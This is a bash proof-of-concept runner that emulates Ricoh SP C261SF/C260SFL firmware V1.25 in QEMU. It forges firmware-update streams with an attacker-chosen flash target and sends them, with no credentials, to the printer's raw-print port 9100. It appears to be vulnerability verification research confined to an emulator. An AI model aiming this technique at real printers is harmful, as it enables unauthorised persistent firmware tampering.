#!/usr/bin/env bash
# B07-24 (Ricoh SP C261SF/C260SFL, firmware V1.25) full-system PoC runner.
#
# Boots the unmodified vendor firmware (loader + ThreadX application) in
# qemu-system-arm -M none -cpu arm1176 with the limited peripheral model of
# emulation_evidence/board-22.c (TCG plugin: SPI flash image in RAM, GMAC rings
# bridged to a restricted slirp network, timer/IRQ injection over QTest).
#
# After the guest is up it pushes attacker-built firmware streams to the guest's
# raw-print port (TCP 9100) over a loopback-only forward.  No login and no
# credential of any kind are used.  The emulated flash is a RAM copy that is
# saved to <base>/_work/state.bin when QEMU exits.
#
#   usage: run_poc.sh <base_dir> <259237.zip> [tag] [target] [streams]
#     target   flash base address written into the forged header (default 0xF8020000)
#     streams  comma list name:hold_seconds of files built in <base>/poc
#              (default "A_bad_checksum:12,B_forged:30")
set -euo pipefail
BASE=$(readlink -f "$1")
ZIP=$(readlink -f "$2")
TAG=${3:-25-poc}
STREAMS=${5:-A_bad_checksum:12,B_forged:30}
HERE=$(cd "$(dirname "$0")" && pwd)
PY=$HOME/.conda/envs/iotverify/bin/python
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
umask 077
mkdir -p "$BASE/out" "$BASE/_work/home" "$BASE/_work/tmp" "$BASE/poc"
export TMPDIR=$BASE/_work/tmp
cp "$HERE"/{run_poc.py,nic.py,irq.py,threads.py,board.c,build.sh,extract.py} "$BASE/out/"
chmod u+x "$BASE/out/build.sh"

# 1. unpack (stdlib zipfile + the zlib splitter; nothing from the package is executed)
"$PY" -I -c 'import sys,zipfile; zipfile.ZipFile(sys.argv[1]).extractall(sys.argv[2])' "$ZIP" "$BASE/_work/package"
"$PY" -I "$BASE/out/extract.py" "$BASE/_work/package/V1.25/1.25.brn" "$BASE/_work/images" | head -3

# 2. build the two streams an attacker would send: a 24-byte header (magic
#    1b2a6e10, type 0xD0, additive byte sum, size, load, target) + 4 KiB of data.
#    A = wrong sum (negative control), B = correct sum, attacker-chosen target.
TARGET=${4:-0xF8020000}
"$PY" -I "$HERE/../brn_tool.py" mkpayload "$BASE/poc/payload.bin"
"$PY" -I "$HERE/../brn_tool.py" forge "$BASE/poc/A_bad_checksum.bin" --data "$BASE/poc/payload.bin" \
      --target "$TARGET" --id 0xAA --sum bad
"$PY" -I "$HERE/../brn_tool.py" forge "$BASE/poc/B_forged.bin" --data "$BASE/poc/payload.bin" \
      --target "$TARGET" --id 0xAA --sum ok

# 3. peripheral model plugin
cd "$BASE"
bash out/build.sh out/board.c

# 4. boot (about 85 s to "Accepting for service ... port 9100"), then send the PoC streams
export B07_POC_DIR="$BASE/poc"
export B07_POC_STREAMS="$STREAMS"
timeout -k 8 300 "$PY" -I -c '
import sys, runpy
sys.path.insert(0, sys.argv[1])          # only this PoC'"'"'s own harness directory
sys.argv = [sys.argv[1] + "/run_poc.py"] + sys.argv[2:]
runpy.run_path(sys.argv[0], run_name="__main__")
' "$BASE/out" "$TAG" loader 100 plugin \
  0xf0037015=0x60 0xf008c004=0x800 0xf008c808=0x40000 0xf008df10=0x32 0xf008df38=1 \
  0xf00a402c=0xa 0xf00a4070=0x11111 0xf008df08=7 0xf008c80c=0xf 0xf008c448=1 \
  0xf008b004=8 0xf0020144=0x1000 0xf0046015=0x60 0xf0014014=0x80000000 0xf0035020=3 \
  0xf0018020=0x2037 irq nv tasks slirp home factory_net window alias
rc=$?
echo "run_poc.py exit status: $rc"
exit $rc
